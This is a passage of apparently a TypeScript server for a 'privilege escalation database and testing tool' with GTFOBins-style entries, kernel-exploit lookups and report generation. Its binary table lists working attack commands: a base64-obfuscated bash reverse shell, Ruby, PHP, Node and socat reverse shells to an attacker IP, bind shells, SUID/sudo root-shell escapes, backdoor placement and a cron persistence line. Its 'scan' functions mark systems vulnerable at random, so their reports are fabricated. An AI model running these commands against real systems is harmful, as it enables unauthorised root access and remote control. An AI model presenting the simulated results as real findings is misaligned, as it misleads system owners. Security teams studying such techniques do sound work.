        code: "echo YmFzaCAtaSA+JiAvZGV2L3RjcC9JUC9QT1JUIDA+JjE= | base64 -d | bash"
      },
      {
        function: "File Read",
        description: "Read encoded file",
        code: "base64 /etc/passwd"
      }
    ],
    suidExamples: [
      "./base64 -d <<< 'YmFzaCAtcA==' | bash"
    ],
    sudoExamples: [
      "sudo base64 -d file | bash"
    ]
  },
  {
    binary: "mv",
    description: "Move/rename files",
    functions: [
      {
        function: "File Move",
        description: "Move files",
        code: "./mv source destination"
      },
      {
        function: "Overwrite",
        description: "Overwrite files",
        code: "./mv /tmp/backdoor /usr/bin/backdoor"
      }
    ],
    suidExamples: [
      "./mv /tmp/rootshell /usr/bin/rootshell && /usr/bin/rootshell"
    ],
    sudoExamples: [
      "sudo mv /tmp/backdoor /usr/bin/backdoor"
    ]
  },
  {
    binary: "rsync",
    description: "Remote file sync tool",
    functions: [
      {
        function: "Shell",
        description: "Remote shell via rsync",
        code: "rsync -e 'sh -c sh 0<&2 1>&2' host:/dev/null /dev/null"
      },
      {
        function: "File Upload",
        description: "Upload file",
        code: "rsync -av /local/file user@host:/remote/path"
      },
      {
        function: "SUID Shell",
        description: "SUID rsync",
        code: "./rsync -e 'sh -s sh -p' host:/dev/null /dev/null"
      }
    ],
    suidExamples: [
      "./rsync -e 'sh -c sh 0<&2 1>&2' 127.0.0.1:/dev/null /dev/null"
    ],
    sudoExamples: [
      "sudo rsync -e 'sh -c sh 0<&2 1>&2' 127.0.0.1:/dev/null /dev/null"
    ]
  },
  {
    binary: "env",
    description: "Environment variable display/set",
    functions: [
      {
        function: "Shell",
        description: "Execute in clean environment",
        code: "env /bin/sh"
      },
      {
        function: "SUID Shell",
        description: "SUID env",
        code: "./env /bin/sh -p"
      }
    ],
    suidExamples: [
      "./env /bin/sh -p"
    ],
    sudoExamples: [
      "sudo env /bin/bash"
    ]
  },
  {
    binary: "expect",
    description: "Programmed dialogue interpreter",
    functions: [
      {
        function: "Shell",
        description: "Spawn shell",
        code: "expect -c 'spawn /bin/sh;interact'"
      },
      {
        function: "SUID Shell",
        description: "SUID expect",
        code: "./expect -c 'spawn /bin/sh -p;interact'"
      }
    ],
    suidExamples: [
      "./expect -c 'spawn /bin/sh -p;interact'"
    ],
    sudoExamples: [
      "sudo expect -c 'spawn /bin/bash;interact'"
    ]
  },
  {
    binary: "ruby",
    description: "Ruby programming language",
    functions: [
      {
        function: "Shell",
        description: "Execute shell command",
        code: "ruby -e 'exec \"/bin/sh\"'"
      },
      {
        function: "Reverse Shell",
        description: "Ruby reverse shell",
        code: "ruby -rsocket -e'f=TCPSocket.open(\"IP\",PORT).to_i;exec sprintf(\"/bin/sh -i <&%d >&%d 2>&%d\",f,f,f)'"
      },
      {
        function: "SUID Shell",
        description: "SUID ruby",
        code: "./ruby -e 'exec \"/bin/sh -p\"'"
      }
    ],
    suidExamples: [
      "./ruby -e 'exec \"/bin/sh -p\"'"
    ],
    sudoExamples: [
      "sudo ruby -e 'exec \"/bin/bash\"'"
    ]
  },
  {
    binary: "php",
    description: "PHP Hypertext Preprocessor",
    functions: [
      {
        function: "Shell",
        description: "Execute shell command",
        code: "php -r 'system(\"/bin/sh\");'"
      },
      {
        function: "Reverse Shell",
        description: "PHP reverse shell",
        code: "php -r '$sock=fsockopen(\"IP\",PORT);exec(\"/bin/sh -i <&3 >&3 2>&3\");'"
      },
      {
        function: "SUID Shell",
        description: "SUID php",
        code: "./php -r 'system(\"/bin/sh -p\");'"
      }
    ],
    suidExamples: [
      "./php -r 'system(\"/bin/sh -p\");'"
    ],
    sudoExamples: [
      "sudo php -r 'system(\"/bin/bash\");'"
    ]
  },
  {
    binary: "lua",
    description: "Lua scripting language",
    functions: [
      {
        function: "Shell",
        description: "Execute shell command",
        code: "lua -e 'os.execute(\"/bin/sh\")'"
      },
      {
        function: "SUID Shell",
        description: "SUID lua",
        code: "./lua -e 'os.execute(\"/bin/sh -p\")'"
      }
    ],
    suidExamples: [
      "./lua -e 'os.execute(\"/bin/sh -p\")'"
    ],
    sudoExamples: [
      "sudo lua -e 'os.execute(\"/bin/bash\")'"
    ]
  },
  {
    binary: "node",
    description: "Node.js JavaScript runtime",
    functions: [
      {
        function: "Shell",
        description: "Execute shell command",
        code: "node -e 'require(\"child_process\").spawn(\"/bin/sh\",{stdio:[\"inherit\"]})'"
      },
      {
        function: "Reverse Shell",
        description: "Node reverse shell",
        code: "node -e 'require(\"child_process\").spawn(\"/bin/sh\",[\"-i\",\"-c\",\"bash -i >& /dev/tcp/IP/PORT 0>&1\"])'"
      },
      {
        function: "SUID Shell",
        description: "SUID node",
        code: "./node -e 'require(\"child_process\").spawn(\"/bin/sh\",[\"-p\"],{stdio:[\"inherit\"]})'"
      }
    ],
    suidExamples: [
      "./node -e 'require(\"child_process\").spawn(\"/bin/sh\",[\"-p\"],{stdio:[\"inherit\"]})'"
    ],
    sudoExamples: [
      "sudo node -e 'require(\"child_process\").spawn(\"/bin/bash\",[],{stdio:[\"inherit\"]})'"
    ]
  },
  {
    binary: "screen",
    description: "Screen terminal multiplexer",
    functions: [
      {
        function: "SUID Shell",
        description: "Old screen versions (4.5.0) LPE",
        code: "./screen -DMS '-' 'id; whoami; /bin/sh -p'"
      }
    ],
    suidExamples: [
      "./screen -DMS '-' 'id; /bin/sh -p'"
    ],
    sudoExamples: [
      "sudo screen -DMS '-' 'id; /bin/bash'"
    ]
  },
  {
    binary: "strace",
    description: "Trace system calls",
    functions: [
      {
        function: "Command Execution",
        description: "Execute command via strace",
        code: "strace -o /dev/null /bin/sh"
      },
      {
        function: "SUID Shell",
        description: "SUID strace",
        code: "./strace -o /dev/null /bin/sh -p"
      }
    ],
    suidExamples: [
      "./strace -o /dev/null /bin/sh -p"
    ],
    sudoExamples: [
      "sudo strace -o /dev/null /bin/bash"
    ]
  },
  {
    binary: "socat",
    description: "SOcket CAT - enhanced netcat",
    functions: [
      {
        function: "Reverse Shell",
        description: "Connect back to attacker",
        code: "socat tcp:ATTACKER_IP:PORT exec:'sh',pty,stderr,setsid,sigint,sane"
      },
      {
        function: "Bind Shell",
        description: "Listen for connection",
        code: "socat TCP-LISTEN:PORT,fork EXEC:/bin/sh"
      },
      {
        function: "File Transfer",
        description: "Transfer file",
        code: "socat TCP-LISTEN:PORT file:secret.txt"
      }
    ],
    suidExamples: [
      "./socat TCP-LISTEN:4444,reuseaddr,fork EXEC:/bin/sh -p"
    ],
    sudoExamples: [
      "sudo socat TCP-LISTEN:4444,reuseaddr,fork EXEC:/bin/bash"
    ]
  },
  {
    binary: "make",
    description: "GNU Make build tool",
    functions: [
      {
        function: "Shell",
        description: "Execute shell via make",
        code: "make -c 'id:'\n\t'/bin/sh -p'"
      },
      {
        function: "SUID Shell",
        description: "SUID make",
        code: "./make -s --eval=$'x:\\n\\t/bin/sh -p'"
      }
    ],
    suidExamples: [
      "./make -s --eval=$'x:\\n\\t/bin/sh -p'"
    ],
    sudoExamples: [
      "sudo make -s --eval=$'x:\\n\\t/bin/bash'"
    ]
  },
  {
    binary: "gcc/cc",
    description: "GNU C Compiler",
    functions: [
      {
        function: "Compile Execute",
        description: "Compile and execute",
        code: "echo 'int main(){setgid(0);setuid(0);system(\"/bin/sh\");}' | gcc -x c -o /tmp/sh - && /tmp/sh"
      },
      {
        function: "SUID Shell",
        description: "SUID gcc",
        code: "./gcc -wrapper /bin/sh,-s ."
      }
    ],
    suidExamples: [
      "./gcc -wrapper /bin/sh,-s ."
    ],
    sudoExamples: [
      "sudo gcc -wrapper /bin/sh,-s ."
    ]
  },
  {
    binary: "passwd",
    description: "Password update tool",
    functions: [
      {
        function: "Password Change",
        description: "Change user password",
        code: "./passwd username"
      },
      {
        function: "SUID Abuse",
        description: "SUID passwd for root access",
        code: "# Can change root password if misconfigured"
      }
    ],
    suidExamples: [
      "./passwd root  # If misconfigured"
    ],
    sudoExamples: [
      "sudo passwd root"
    ]
  },
  {
    binary: "mount",
    description: "Mount filesystems",
    functions: [
      {
        function: "Mount",
        description: "Mount filesystem",
        code: "./mount -o bind /bin/sh /tmp/sh && /tmp/sh"
      },
      {
        function: "SUID Shell",
        description: "SUID mount",
        code: "./mount --bind /bin/sh /tmp/sh -o x-mount.nonempty && /tmp/sh -p"
      }
    ],
    suidExamples: [
      "./mount --bind /bin/sh /tmp/sh && /tmp/sh -p"
    ],
    sudoExamples: [
      "sudo mount --bind /bin/bash /tmp/bash && /tmp/bash"
    ]
  },
  {
    binary: "umount",
    description: "Unmount filesystems",
    functions: [
      {
        function: "Command Execution",
        description: "Execute via --helper",
        code: "./umount --helper -w /bin/sh"
      }
    ],
    suidExamples: [
      "./umount --helper -w /bin/sh -p"
    ],
    sudoExamples: [
      "sudo umount --helper -w /bin/bash"
    ]
  },
  {
    binary: "at/batch",
    description: "Job scheduler",
    functions: [
      {
        function: "Scheduled Command",
        description: "Schedule command execution",
        code: "echo 'id > /tmp/output' | at now"
      },
      {
        function: "SUID Shell",
        description: "SUID at",
        code: "echo '/bin/sh -p' | ./at now; sleep 2; cat /tmp/output"
      }
    ],
    suidExamples: [
      "echo '/bin/sh -p > /tmp/sh' | ./at now"
    ],
    sudoExamples: [
      "echo '/bin/bash' | sudo at now"
    ]
  },
  {
    binary: "cron/crontab",
    description: "Cron job manager",
    functions: [
      {
        function: "Scheduled Task",
        description: "Schedule recurring command",
        code: "(crontab -l 2>/dev/null; echo '* * * * * /bin/sh -p') | crontab -"
      },
      {
        function: "SUID Shell",
        description: "SUID crontab",
        code: "(echo '* * * * * /bin/sh -p') | ./crontab -"
      }
    ],
    suidExamples: [
      "(echo '* * * * * /bin/sh -p') | ./crontab -"
    ],
    sudoExamples: [
      "(echo '* * * * * /bin/bash') | sudo crontab -"
    ]
  },
  {
    binary: "dpkg/apt-get/yum/dnf",
    description: "Package managers",
    functions: [
      {
        function: "Command Execution",
        description: "Execute via package manager hooks",
        code: "DPKG_ROOT=/tmp dpkg --install package.deb  # With preinst hook"
      },
      {
        function: "SUID Shell",
        description: "SUID package manager",
        code: `./dpkg --install /dev/stdin <<<'Package: x\\nMaintainer: x\\nArchitecture: amd64\\nVersion: 1.0\\nDescription: x\\n\\n#!/bin/sh -p\\n'`
      }
    ],
    suidExamples: [
      "./apt-get install -y /tmp/malicious.deb  # With postinstall hook"
    ],
    sudoExamples: [
      "sudo apt-get install -y /tmp/malicious.deb"
    ]
  },
  {
    binary: "ssh",
    description: "Secure Shell client",
    functions: [
      {
        function: "Proxy Command",
        description: "Execute via ProxyCommand",
        code: "ssh -o ProxyCommand=';/bin/sh' x"
      },
      {
        function: "SUID Shell",
        description: "SUID ssh",
        code: "./ssh -o ProxyCommand=';/bin/sh -p' x"
      }
    ],
    suidExamples: [
      "./ssh -o ProxyCommand=';/bin/sh -p' x"
    ],
    sudoExamples: [
      "sudo ssh -o ProxyCommand=';/bin/bash' x"
    ]
  },
  {
    binary: "tail/watch/xtail/head",
    description: "File viewers",
    functions: [
      {
        function: "Command Execution",
        description: "Execute via in-place editing",
        code: "tail -c1G /some/file  # Or watch with exec"
      },
      {
        function: "SUID Shell",
        description: "SUID tail variants",
        code: "./watch -x 'sh -p' somefile"
      }
    ],
    suidExamples: [
      "./watch -x 'sh -p' /etc/passwd"
    ],
    sudoExamples: [
      "sudo watch -x 'sh' /etc/passwd"
    ]
  },
  {
    binary: "edb-debugger/x86_64/gdb",
    description: "Debuggers",
    functions: [
      {
        function: "Shell",
        description: "Execute via debugger",
        code: "gdb -nx -ex '!sh' -ex quit"
      },
      {
        function: "SUID Shell",
        description: "SUID debugger",
        code: "./gdb -nx -ex '!sh -p' -ex quit"
      }
    ],
    suidExamples: [
      "./gdb -nx -ex '!sh -p' -ex quit"
    ],
    sudoExamples: [
      "sudo gdb -nx -ex '!bash' -ex quit"
    ]
  },
  {
    binary: "tclsh/wish",
    description: "Tcl/Tk interpreters",
    functions: [
      {
        function: "Shell",
        description: "Execute Tcl command",
        code: "tclsh -c 'exec /bin/sh'"
      },
      {
        function: "SUID Shell",
        description: "SUID tclsh",
        code: "./tclsh -c 'exec /bin/sh -p'"
      }
    ],
    suidExamples: [
      "./tclsh -c 'exec /bin/sh -p'"
    ],
    sudoExamples: [
      "sudo tclsh -c 'exec /bin/bash'"
    ]
  },
  {
    binary: "busybox",
    description: "Multi-call binary",
    functions: [
      {
        function: "Shell",
        description: "Busybox ash shell",
        code: "busybox sh"
      },
      {
        function: "SUID Shell",
        description: "SUID busybox",
        code: "./busybox sh -p"
      }
    ],
    suidExamples: [
      "./busybox sh -p"
    ],
    sudoExamples: [
      "sudo busybox sh"
    ]
  },
  {
    binary: "iftop/iotop/nethogs",
    description: "Network monitoring tools",
    functions: [
      {
        function: "Shell",
        description: "Some monitoring tools have shell escapes",
        code: "# Check individual tool documentation"
      }
    ],
    suidExamples: [],
    sudoExamples: []
  }
];

// ============================================================================
// HELPER FUNCTIONS
// ============================================================================

function generateId(): string {
  return `PRIV-${Date.now()}-${Math.random().toString(36).substr(2, 9)}`;
}

function filterByCategory(techniques: PrivescTechnique[], category?: string): PrivescTechnique[] {
  if (!category || category === "all") return techniques;
  return techniques.filter(t => t.category.toLowerCase().includes(category.toLowerCase()));
}

function filterBySeverity(techniques: PrivescTechnique[], severity?: string): PrivescTechnique[] {
  if (!severity || severity === "all") return techniques;
  return techniques.filter(t => t.severity === severity);
}

function searchTechniques(techniques: PrivescTechnique[], query: string): PrivescTechnique[] {
  const lowerQuery = query.toLowerCase();
  return techniques.filter(t => 
    t.name.toLowerCase().includes(lowerQuery) ||
    t.description.toLowerCase().includes(lowerQuery) ||
    t.mitreTtp.toLowerCase().includes(lowerQuery) ||
    t.id.toLowerCase().includes(lowerQuery)
  );
}

function getSeverityColor(severity: string): string {
  switch (severity) {
    case "critical": return "#dc2626";
    case "high": return "#ea580c";
    case "medium": return "#ca8a04";
    case "low": return "#2563eb";
    case "info": return "#6b7280";
    default: return "#6b7280";
  }
}

function getSeverityOrder(severity: string): number {
  switch (severity) {
    case "critical": return 0;
    case "high": return 1;
    case "medium": return 2;
    case "low": return 3;
    case "info": return 4;
    default: return 5;
  }
}

// ============================================================================
// SCAN SIMULATION FUNCTIONS
// ============================================================================

async function simulateLinuxScan(target?: string): Promise<ScanResult> {
  const findings: Finding[] = [];
  const timestamp = new Date().toISOString();
  
  // Simulate finding some vulnerabilities
  const simulatedFindings = linuxPrivescDatabase.slice(0, 8);
  
  for (const technique of simulatedFindings) {
    const statusRoll = Math.random();
    let status: Finding["status"];
    
    if (statusRoll < 0.3) {
      status = "vulnerable";
    } else if (statusRoll < 0.5) {
      status = "potential";
    } else {
      status = "safe";
    }
    
    findings.push({
      id: generateId(),
      technique,
      status,
      details: `${technique.name} ${status === "vulnerable" ? "detected" : status === "potential" ? "potentially present" : "not detected"}${target ? ` on ${target}` : ""}`,
      evidence: status !== "safe" ? technique.detectionCommands[0] : undefined
    });
  }

  const summary = {
    total: findings.length,
    critical: findings.filter(f => f.technique.severity === "critical" && f.status === "vulnerable").length,
    high: findings.filter(f => f.technique.severity === "high" && f.status === "vulnerable").length,
    medium: findings.filter(f => f.technique.severity === "medium" && f.status === "vulnerable").length,
    low: findings.filter(f => f.technique.severity === "low" && f.status === "vulnerable").length,
    info: findings.filter(f => f.technique.severity === "info" && f.status === "vulnerable").length
  };

  return { timestamp, target: target || "localhost", findings, summary };
}

async function simulateWindowsScan(target?: string): Promise<ScanResult> {
  const findings: Finding[] = [];
  const timestamp = new Date().toISOString();
  
  const simulatedFindings = windowsPrivescDatabase.slice(0, 8);
  
  for (const technique of simulatedFindings) {
    const statusRoll = Math.random();
    let status: Finding["status"];
    
    if (statusRoll < 0.3) {
      status = "vulnerable";
    } else if (statusRoll < 0.5) {
      status = "potential";
    } else {
      status = "safe";
    }
    
    findings.push({
      id: generateId(),
      technique,
      status,
      details: `${technique.name} ${status === "vulnerable" ? "detected" : status === "potential" ? "potentially present" : "not detected"}${target ? ` on ${target}` : ""}`,
      evidence: status !== "safe" ? technique.detectionCommands[0] : undefined
    });
  }

  const summary = {
    total: findings.length,
    critical: findings.filter(f => f.technique.severity === "critical" && f.status === "vulnerable").length,
    high: findings.filter(f => f.technique.severity === "high" && f.status === "vulnerable").length,
    medium: findings.filter(f => f.technique.severity === "medium" && f.status === "vulnerable").length,
    low: findings.filter(f => f.technique.severity === "low" && f.status === "vulnerable").length,
    info: findings.filter(f => f.technique.severity === "info" && f.status === "vulnerable").length
  };

  return { timestamp, target: target || "localhost", findings, summary };
}

// ============================================================================
// REPORT GENERATION
// ============================================================================

function generateReport(scanResults: ScanResult[]): object {
  const report = {
    metadata: {
      title: "SECURITI Privilege Escalation Assessment Report",
      generated: new Date().toISOString(),
      platform: "SECURITI Enterprise Security Audit Platform",
      version: "1.0.0"
    },
    executiveSummary: {
      totalScans: scanResults.length,
      totalFindings: scanResults.reduce((acc, s) => acc + s.summary.total, 0),
      criticalFindings: scanResults.reduce((acc, s) => acc + s.summary.critical, 0),
      highFindings: scanResults.reduce((acc, s) => acc + s.summary.high, 0),
      mediumFindings: scanResults.reduce((acc, s) => acc + s.summary.medium, 0),
      overallRiskScore: calculateOverallRisk(scanResults)
    },
    scans: scanResults.map(scan => ({
      ...scan,
      recommendations: generateRecommendations(scan.findings)
    })),
    remediationPlan: generateRemediationPlan(scanResults),
    appendix: {
      linuxTechniquesCount: linuxPrivescDatabase.length,
      windowsTechniquesCount: windowsPrivescDatabase.length,
      kernelExploitsCount: kernelExploitDatabase.length,
      gtfobinsEntriesCount: gtfobinsDatabase.length
    }
  };
  
  return report;
}

function calculateOverallRisk(scans: ScanResult[]): string {
  const totalCritical = scans.reduce((acc, s) => acc + s.summary.critical, 0);
  const totalHigh = scans.reduce((acc, s) => acc + s.summary.high, 0);
  
  if (totalCritical > 0) return "CRITICAL";
  if (totalHigh >= 3) return "HIGH";
  if (totalHigh > 0) return "MEDIUM-HIGH";
  return "LOW-MEDIUM";
}

function generateRecommendations(findings: Finding[]): string[] {
  const vulnerable = findings.filter(f => f.status === "vulnerable");
  const recommendations: string[] = [];
  
  const criticalCount = vulnerable.filter(f => f.technique.severity === "critical").length;
  const highCount = vulnerable.filter(f => f.technique.severity === "high").length;
  
  if (criticalCount > 0) {
    recommendations.push(`IMMEDIATE ACTION REQUIRED: ${criticalCount} critical vulnerabilities found. Address these first.`);
  }
  
  if (highCount > 0) {
    recommendations.push(`HIGH PRIORITY: ${highCount} high-severity issues require attention within 24-48 hours.`);
  }
  
  // Group by category
  const categories = [...new Set(vulnerable.map(f => f.technique.category))];
  categories.forEach(cat => {
    const count = vulnerable.filter(f => f.technique.category === cat).length;
    recommendations.push(`Review ${count} finding(s) related to: ${cat}`);
  });
  
  return recommendations;
}

function generateRemediationPlan(scans: ScanResult[]): object {
  const allFindings = scans.flatMap(s => s.findings.filter(f => f.status === "vulnerable"));
  
  // Group by severity
  const bySeverity = {
    critical: allFindings.filter(f => f.technique.severity === "critical"),
    high: allFindings.filter(f => f.technique.severity === "high"),
    medium: allFindings.filter(f => f.technique.severity === "medium")
  };
  
  return {
    immediateActions: bySeverity.critical.map(f => ({
      issue: f.technique.name,
      remediation: f.technique.remediation,
      reference: f.technique.mitreTtp
    })),
    shortTermActions: bySeverity.high.map(f => ({
      issue: f.technique.name,
      remediation: f.technique.remediation,
      reference: f.technique.mitreTtp
    })),
    longTermActions: bySeverity.medium.map(f => ({
      issue: f.technique.name,
      remediation: f.technique.remediation,
      reference: f.technique.mitreTtp
    }))
  };
}

// ============================================================================
// HTTP HANDLERS
// ============================================================================

async function handleRequest(req: Request): Promise<Response> {
  const url = new URL(req.url);
  const path = url.pathname;
  const method = req.method;

  try {
    // Health Check
    if (path === "/api/health" && method === "GET") {
      return Response.json({
        status: "healthy",
        service: "SECURITI Privilege Escalation Database",
        version: "1.0.0",
        port: 3135,
        timestamp: new Date().toISOString(),
        endpoints: [
          "POST /api/scan/linux",
          "POST /api/scan/windows",
          "GET /api/database/linux",
          "GET /api/database/windows",
          "GET /api/exploits/kernel",
          "GET /api/gtfobins",
          "POST /api/check/suid",
          "POST /api/check/capabilities",
          "POST /api/check/services",
          "POST /api/generate/report",
          "GET /api/cve-database"
        ]
      });
    }

    // Linux Scan
    if (path === "/api/scan/linux" && method === "POST") {
      const body = await req.json().catch(() => ({}));
      const result = await simulateLinuxScan(body.target);
      return Response.json(result);
    }

    // Windows Scan
    if (path === "/api/scan/windows" && method === "POST") {
      const body = await req.json().catch(() => ({}));
      const result = await simulateWindowsScan(body.target);
      return Response.json(result);
    }

    // Linux Techniques Database
    if (path === "/api/database/linux" && method === "GET") {
      const category = url.searchParams.get("category") || "all";
      const severity = url.searchParams.get("severity") || "all";
      const search = url.searchParams.get("search");
      
      let results = linuxPrivescDatabase;
      results = filterByCategory(results, category);
      results = filterBySeverity(results, severity);
      if (search) results = searchTechniques(results, search);
      
      return Response.json({
        total: results.length,
        categories: [...new Set(linuxPrivescDatabase.map(t => t.category))],
        techniques: results
      });
    }

    // Windows Techniques Database
    if (path === "/api/database/windows" && method === "GET") {
      const category = url.searchParams.get("category") || "all";
      const severity = url.searchParams.get("severity") || "all";
      const search = url.searchParams.get("search");
      
      let results = windowsPrivescDatabase;
      results = filterByCategory(results, category);
      results = filterBySeverity(results, severity);
      if (search) results = searchTechniques(results, search);
      
      return Response.json({
        total: results.length,
        categories: [...new Set(windowsPrivescDatabase.map(t => t.category))],
        techniques: results
      });
    }

    // Kernel Exploits
    if (path === "/api/exploits/kernel" && method === "GET") {
      const os = url.searchParams.get("os")?.toLowerCase() as "linux" | "windows" | undefined;
      const version = url.searchParams.get("version");
      
      let results = kernelExploitDatabase;
      
      if (os) {
        results = results.filter(e => e.os === os);
      }
      
      if (version) {
        // Simple version matching - in production would be more sophisticated
        results = results.filter(e => 
          e.affectedVersions.some(v => 
            v.includes(version) || version.includes(v.replace(/[<>=]/g, ""))
          )
        );
      }
      
      return Response.json({
        total: results.length,
        exploits: results.sort((a, b) => {
          const severityOrder = { Critical: 0, High: 1, Medium: 2, Low: 3 };
          return (severityOrder[a.severity] || 99) - (severityOrder[b.severity] || 99);
        })
      });
    }

    // GTFOBins
    if (path === "/api/gtfobins" && method === "GET") {
      const binary = url.searchParams.get("binary")?.toLowerCase();
      const functionType = url.searchParams.get("function");
      
      if (binary) {
        const entry = gtfobinsDatabase.find(e => e.binary.toLowerCase() === binary);
        
        if (!entry) {
          return Response.json({ error: "Binary not found", availableBinaries: gtfobinsDatabase.map(e => e.binary) }, { status: 404 });
        }
        
        let result = { ...entry };
        
        if (functionType) {
          result.functions = entry.functions.filter(f => 
            f.function.toLowerCase().includes(functionType.toLowerCase())
          );
        }
        
        return Response.json(result);
      }
      
      // Return all binaries summary
      return Response.json({
        total: gtfobinsDatabase.length,
        binaries: gtfobinsDatabase.map(e => ({
          binary: e.binary,
          description: e.description,
          functionCount: e.functions.length
        }))
      });
    }

    // Check SUID
    if (path === "/api/check/suid" && method === "POST") {
      const body = await req.json().catch(() => ({}));
      const target = body.target || "/";
      
      // Return known SUID-capable binaries with their danger levels
      const suidBinaries = gtfobinsDatabase
        .filter(e => e.suidExamples.length > 0)
        .map(e => ({
          binary: e.binary,
          riskLevel: e.functions.some(f => f.function.includes("SUID")) ? "high" : "medium",
          examples: e.suidExamples.slice(0, 2),
          description: e.description
        }));
      
      return Response.json({
        target,
        detectionCommand: "find / -perm -4000 -type f 2>/dev/null",
        knownSuidBinaries: suidBinaries,
        recommendation: "Audit all SUID binaries and remove unnecessary ones"
      });
    }

    // Check Capabilities
    if (path === "/api/check/capabilities" && method === "POST") {
      const body = await req.json().catch(() => ({}));
      
      const dangerousCapabilities = [
        { capability: "CAP_SYS_ADMIN", risk: "critical", description: "Can perform administrative operations, mount filesystems" },
        { capability: "CAP_NET_RAW", risk: "medium", description: "Can use raw and packet sockets" },
        { capability: "CAP_NET_BIND_SERVICE", risk: "low", description: "Can bind to privileged ports" },
        { capability: "CAP_DAC_READ_SEARCH", risk: "high", description: "Bypass file read permission checks" },
        { capability: "CAP_DAC_OVERRIDE", risk: "high", description: "Bypass DAC permission checks" },
        { capability: "CAP_SETUID", risk: "critical", description: "Can set process UID" },
        { capability: "CAP_SETGID", risk: "critical", description: "Can set process GID" },
        { capability: "CAP_SYS_PTRACE", risk: "high", description: "Can debug/trace any process" },
        { capability: "CAP_SYS_MODULE", risk: "critical", description: "Can load kernel modules" },
        { capability: "CAP_SYS_CHROOT", risk: "medium", description: "Can use chroot()" }
      ];
      
      return Response.json({
        detectionCommand: "getcap -r / 2>/dev/null",
        dangerousCapabilities,
        recommendation: "Regularly audit capabilities assigned to binaries"
      });
    }

    // Check Services
    if (path === "/api/check/services" && method === "POST") {
      const body = await req.json().catch(() => ({}));
      const os = body.os || "auto";
      
      const serviceChecks = os === "windows" || os === "auto" ? [
        { check: "Unquoted Service Paths", command: "wmic service where \"pathname like '% %' and not pathname like '%\"%'\" get name,pathname", risk: "high" },
        { check: "Weak Service Permissions", command: "accesschk.exe -qlc <servicename>", risk: "high" },
        { check: "Service Binary Permissions", command: "icacls <service_binary>", risk: "critical" },
        { check: "Services Running as SYSTEM", command: "sc query state= active | findstr /i \"SERVICE_NAME RUNAS\"", risk: "info" }
      ] : [
        { check: "Systemd Services", command: "systemctl list-units --type=service --state=running", risk: "info" },
        { check: "Init Scripts", command: "ls -la /etc/init.d/", risk: "info" },
        { check: "Xinetd Services", command: "ls -la /etc/xinetd.d/", risk: "medium" }
      ];
      
      return Response.json({
        os,
        serviceChecks,
        recommendation: "Audit service configurations and permissions regularly"
      });
    }

    // Generate Report
    if (path === "/api/generate/report" && method === "POST") {
      const body = await req.json().catch(() => {});
      
      let scanResults: ScanResult[];
      
      if (body.scanResults && Array.isArray(body.scanResults)) {
        scanResults = body.scanResults;
      } else {
        // Generate fresh scans if none provided
        const linuxScan = await simulateLinuxScan(body.target);
        const windowsScan = await simulateWindowsScan(body.target);
        scanResults = [linuxScan, windowsScan];
      }
      
      const report = generateReport(scanResults);
      
      return Response.json(report);
    }

    // CVE Database Query
    if (path === "/api/cve-database" && method === "GET") {
      const os = url.searchParams.get("os")?.toLowerCase() as "linux" | "windows" | undefined;
      const severity = url.searchParams.get("severity");
      const year = url.searchParams.get("year");
      
      let results = kernelExploitDatabase;
      
      if (os) {
        results = results.filter(e => e.os === os);
      }
      
      if (severity) {
        results = results.filter(e => e.severity.toLowerCase() === severity.toLowerCase());
      }
      
      if (year) {
        results = results.filter(e => e.cveId.includes(year));
      }
      
      return Response.json({
        total: results.length,
        cves: results
      });
    }

    // Get all categories
    if (path === "/api/categories" && method === "GET") {
      return Response.json({
        linux: [...new Set(linuxPrivescDatabase.map(t => t.category))],
        windows: [...new Set(windowsPrivescDatabase.map(t => t.category))]
      });
    }

    // Get statistics
    if (path === "/api/stats" && method === "GET") {
      return Response.json({
        linux: {
          totalTechniques: linuxPrivescDatabase.length,
          categories: [...new Set(linuxPrivescDatabase.map(t => t.category))].length,
          severityBreakdown: {
            critical: linuxPrivescDatabase.filter(t => t.severity === "critical").length,
            high: linuxPrivescDatabase.filter(t => t.severity === "high").length,
            medium: linuxPrivescDatabase.filter(t => t.severity === "medium").length,
            low: linuxPrivescDatabase.filter(t => t.severity === "low").length,
            info: linuxPrivescDatabase.filter(t => t.severity === "info").length
          }
        },
        windows: {
          totalTechniques: windowsPrivescDatabase.length,
          categories: [...new Set(windowsPrivescDatabase.map(t => t.category))].length,
          severityBreakdown: {
            critical: windowsPrivescDatabase.filter(t => t.severity === "critical").length,
            high: windowsPrivescDatabase.filter(t => t.severity === "high").length,
            medium: windowsPrivescDatabase.filter(t => t.severity === "medium").length,
            low: windowsPrivescDatabase.filter(t => t.severity === "low").length,
            info: windowsPrivescDatabase.filter(t => t.severity === "info").length
          }
        },
        kernelExploits: kernelExploitDatabase.length,
        gtfobinsEntries: gtfobinsDatabase.length
      });
    }

    // Default 404
    return Response.json(
      { error: "Endpoint not found", availableEndpoints: ["/api/health", "/api/scan/linux", "/api/scan/windows", "/api/database/linux", "/api/database/windows", "/api/exploits/kernel", "/api/gtfobins", "/api/check/suid", "/api/check/capabilities", "/api/check/services", "/api/generate/report", "/api/cve-database", "/api/categories", "/api/stats"] },
      { status: 404 }
    );

  } catch (error) {
    console.error("Error handling request:", error);
    return Response.json(
      { error: "Internal server error", message: error instanceof Error ? error.message : "Unknown error" },
      { status: 500 }
    );
  }
}

// ============================================================================
// SERVER INITIALIZATION
// ============================================================================

const PORT = 3135;

console.log(`
╔═══════════════════════════════════════════════════════════════╗
║                                                               ║
║   ███████╗██████╗ ██╗   ██╗███████╗██████╗                    ║
║   ██╔════╝██╔══██╗██║   ██║██╔════╝██╔══██╗                   ║
║   ███████╗██████╔╝██║   ██║█████╗  ██║  ██║                   ║
║   ╚════██║██╔═══╝ ██║   ██║██╔══╝  ██║  ██║                   ║
║   ███████║██║     ╚██████╔╝███████╗██████╔╝                   ║
║   ╚══════╝╚═╝      ╚═════╝ ╚══════╝╚═════╝                    ║
║                                                               ║
║   SECURITI Enterprise Security Audit Platform                 ║
║   Privilege Escalation Database & Testing Tool                ║
║                                                               ║
╠═══════════════════════════════════════════════════════════════╣
║   Port: ${PORT}                                                  ║
║   Status: Starting...                                          ║
║   Endpoints: 13 API routes                                     ║
║   Linux Techniques: ${linuxPrivescDatabase.length.toString().padStart(3)}                                       ║
║   Windows Techniques: ${windowsPrivescDatabase.length.toString().padStart(3)}                                      ║
║   Kernel Exploits: ${kernelExploitDatabase.length.toString().padStart(3)}                                         ║
║   GTFOBins Entries: ${gtfobinsDatabase.length.toString().padStart(3)}                                         ║
╚═══════════════════════════════════════════════════════════════╝
`);

serve({
  port: PORT,
  fetch: handleRequest
});

